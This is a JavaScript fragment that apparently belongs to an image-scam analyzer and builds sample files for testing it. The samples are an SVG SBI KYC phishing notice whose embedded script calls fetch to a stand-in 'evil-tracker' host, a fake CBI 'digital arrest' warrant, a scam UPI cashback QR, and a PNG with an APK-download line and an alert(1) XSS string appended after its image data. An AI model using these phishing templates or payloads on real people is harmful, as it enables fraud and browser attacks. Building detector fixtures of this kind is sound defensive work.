    ctx.fillStyle = "#0f172a";
    ctx.fillRect(x, y, 7 * mod, 7 * mod);
    ctx.fillStyle = "#ffffff";
    ctx.fillRect(x + mod, y + mod, 5 * mod, 5 * mod);
    ctx.fillStyle = "#0f172a";
    ctx.fillRect(x + 2 * mod, y + 2 * mod, 3 * mod, 3 * mod);
  }

  function createSampleImageFile(sampleId) {
    if (sampleId === "svg_xss") {
      var svg =
        '<svg xmlns="http://www.w3.org/2000/svg" width="520" height="240" viewBox="0 0 520 240">\n' +
        '  <rect width="520" height="240" fill="#0f172a"/>\n' +
        '  <text x="30" y="70" fill="#f87171" font-family="sans-serif" font-size="22" font-weight="bold">SBI KYC VERIFICATION NOTICE</text>\n' +
        '  <text x="30" y="115" fill="#e2e8f0" font-family="sans-serif" font-size="15">Click button below to avoid account freeze today</text>\n' +
        '  <a href="http://sbi-kyc-alert.xyz/login">\n' +
        '    <rect x="30" y="145" width="210" height="44" rx="8" fill="#dc2626"/>\n' +
        '    <text x="58" y="173" fill="#ffffff" font-family="sans-serif" font-size="15">Verify Account Now</text>\n' +
        '  </a>\n' +
        '  <script>/* Simulated XSS beacon */ fetch("http://evil-tracker.xyz/steal");</script>\n' +
        '</svg>';
      var svgFile = new File([svg], "SBI_KYC_Alert.svg", { type: "image/svg+xml" });
      return Promise.resolve({
        file: svgFile,
        observedText: "SBI KYC Verification Notice — Verify at http://sbi-kyc-alert.xyz/login"
      });
    }

    var canvas = document.createElement("canvas");
    canvas.width = 640;
    canvas.height = 400;
    var ctx = canvas.getContext("2d");

    if (sampleId === "fake_warrant") {
      ctx.fillStyle = "#f8fafc";
      ctx.fillRect(0, 0, 640, 400);
      ctx.fillStyle = "#0f172a";
      ctx.fillRect(0, 0, 640, 66);
      ctx.fillStyle = "#ffffff";
      ctx.font = "bold 20px sans-serif";
      ctx.fillText("CENTRAL BUREAU OF INVESTIGATION — DIGITAL ARREST ORDER", 22, 40);

      ctx.fillStyle = "#0f172a";
      ctx.font = "bold 16px sans-serif";
      ctx.fillText("CASE REF: CBI/MUM/2026/9941 — NON-BAILABLE WARRANT", 28, 108);
      ctx.font = "14px sans-serif";
      ctx.fillStyle = "#334155";
      ctx.fillText("Your Aadhaar is linked to illegal parcel seizure. Stay on Skype video call", 28, 146);
      ctx.fillText("and verify escrow at http://sbi-kyc-alert.xyz immediately or face arrest.", 28, 172);

      // High-contrast red stamp (creates distinct ELA edge difference)
      ctx.strokeStyle = "#dc2626";
      ctx.lineWidth = 4;
      ctx.strokeRect(410, 220, 190, 96);
      ctx.fillStyle = "#dc2626";
      ctx.font = "bold 18px sans-serif";
      ctx.fillText("URGENT SEIZURE", 426, 264);
      ctx.font = "bold 14px sans-serif";
      ctx.fillText("DIAL NO ONE • PAY NOW", 422, 292);

      return canvasToUint8Array(canvas, "image/png").then(function (pngBytes) {
        var patched = injectPngTextChunks(pngBytes, {
          Software: "Adobe Photoshop 25.0 (Forged Template)",
          Comment: "CBI Digital Arrest Warrant — http://sbi-kyc-alert.xyz"
        });
        return {
          file: new File([patched], "CBI_Arrest_Warrant_Notice.png", { type: "image/png" }),
          observedText: "CBI Warrant Notice: Stay on Skype video call and verify account at http://sbi-kyc-alert.xyz immediately"
        };
      });
    }

    if (sampleId === "malicious_qr") {
      ctx.fillStyle = "#ffffff";
      ctx.fillRect(0, 0, 640, 400);
      ctx.fillStyle = "#1e3a8a";
      ctx.fillRect(0, 0, 640, 62);
      ctx.fillStyle = "#ffffff";
      ctx.font = "bold 20px sans-serif";
      ctx.fillText("SCAN QR TO CLAIM ₹5,000 KYC CASHBACK REFUND", 38, 38);

      // Draw crisp QR geometry with 3 finder patterns (detected offline & visually clear)
      var qrX = 220;
      var qrY = 92;
      var mod = 8;
      ctx.fillStyle = "#ffffff";
      ctx.fillRect(qrX - 10, qrY - 10, 21 * mod + 20, 21 * mod + 20);
      drawFinderPattern(ctx, qrX, qrY, mod);
      drawFinderPattern(ctx, qrX + 14 * mod, qrY, mod);
      drawFinderPattern(ctx, qrX, qrY + 14 * mod, mod);

      // Deterministic pseudo-modules inside matrix
      ctx.fillStyle = "#0f172a";
      for (var r = 0; r < 21; r++) {
        for (var c = 0; c < 21; c++) {
          var inTopLeft = r < 8 && c < 8;
          var inTopRight = r < 8 && c > 12;
          var inBottomLeft = r > 12 && c < 8;
          if (!inTopLeft && !inTopRight && !inBottomLeft && ((r * 7 + c * 11) % 3 === 0)) {
            ctx.fillRect(qrX + c * mod, qrY + r * mod, mod, mod);
          }
        }
      }

      ctx.fillStyle = "#334155";
      ctx.font = "14px sans-serif";
      ctx.fillText("Payee UPI: upi://pay?pa=refund-kyc@okaxis&pn=RBI_Refund&am=4999&tn=KYC_Verify", 42, 318);
      ctx.fillStyle = "#dc2626";
      ctx.font = "bold 14px sans-serif";
      ctx.fillText("Link: https://bit.ly/claim-upi-refund-91", 172, 350);

      return canvasToUint8Array(canvas, "image/png").then(function (pngBytes) {
        var patched = injectPngTextChunks(pngBytes, {
          Comment: "upi://pay?pa=refund-kyc@okaxis&pn=RBI_Refund&am=4999&tn=KYC_Verify https://bit.ly/claim-upi-refund-91"
        });
        return {
          file: new File([patched], "Cashback_QR_Scam.png", { type: "image/png" }),
          observedText: "Scan QR to claim ₹5,000 refund: upi://pay?pa=refund-kyc@okaxis&pn=RBI_Refund&am=4999&tn=KYC_Verify https://bit.ly/claim-upi-refund-91"
        };
      });
    }

    if (sampleId === "polyglot_apk") {
      ctx.fillStyle = "#eff6ff";
      ctx.fillRect(0, 0, 640, 400);
      ctx.fillStyle = "#1e3a8a";
      ctx.font = "bold 22px sans-serif";
      ctx.fillText("RTO e-Challan Receipt Preview", 150, 175);
      ctx.fillStyle = "#475569";
      ctx.font = "15px sans-serif";
      ctx.fillText("Disguised PNG containing hidden ZIP/APK payload after IEND", 105, 212);

      return canvasToUint8Array(canvas, "image/png").then(function (pngBytes) {
        var hiddenPayload = new TextEncoder().encode(
          "\nPK\x03\x04HIDDEN_PAYLOAD_eChallan_Pay.apk http://192.168.45.12/rbi-app.apk <script>alert(1)</script>"
        );
        var combined = new Uint8Array(pngBytes.length + hiddenPayload.length);
        combined.set(pngBytes, 0);
        combined.set(hiddenPayload, pngBytes.length);
        return {
          file: new File([combined], "eChallan_Receipt_Polyglot.png", { type: "image/png" }),
          observedText: ""
        };
      });
    }

    // Default: safe_advisory
    ctx.fillStyle = "#0f172a";
    ctx.fillRect(0, 0, 640, 400);
    ctx.fillStyle = "#34d399";
    ctx.font = "bold 22px sans-serif";
    ctx.fillText("OFFICIAL CYBER AWARENESS ADVISORY", 102, 130);
    ctx.fillStyle = "#e2e8f0";
    ctx.font = "16px sans-serif";
    ctx.fillText("Verify suspicious links before clicking. Never share OTP or PIN.", 88, 185);
    ctx.fillStyle = "#93c5fd";
    ctx.font = "bold 16px monospace";
    ctx.fillText("Dial 1930  •  https://cybercrime.gov.in", 136, 240);

    return canvasToUint8Array(canvas, "image/png").then(function (pngBytes) {
      var patched = injectPngTextChunks(pngBytes, {
        Description: "Official advisory portal https://cybercrime.gov.in"
      });
      return {
        file: new File([patched], "Official_1930_Advisory.png", { type: "image/png" }),
        observedText: "Official advisory: Dial 1930 or visit https://cybercrime.gov.in"
      };
    });
  }

  global.CSAPImageAnalyzer = {
    analyzeImageFile: analyzeImageFile,
    createSampleImageFile: createSampleImageFile
  };
})(window);
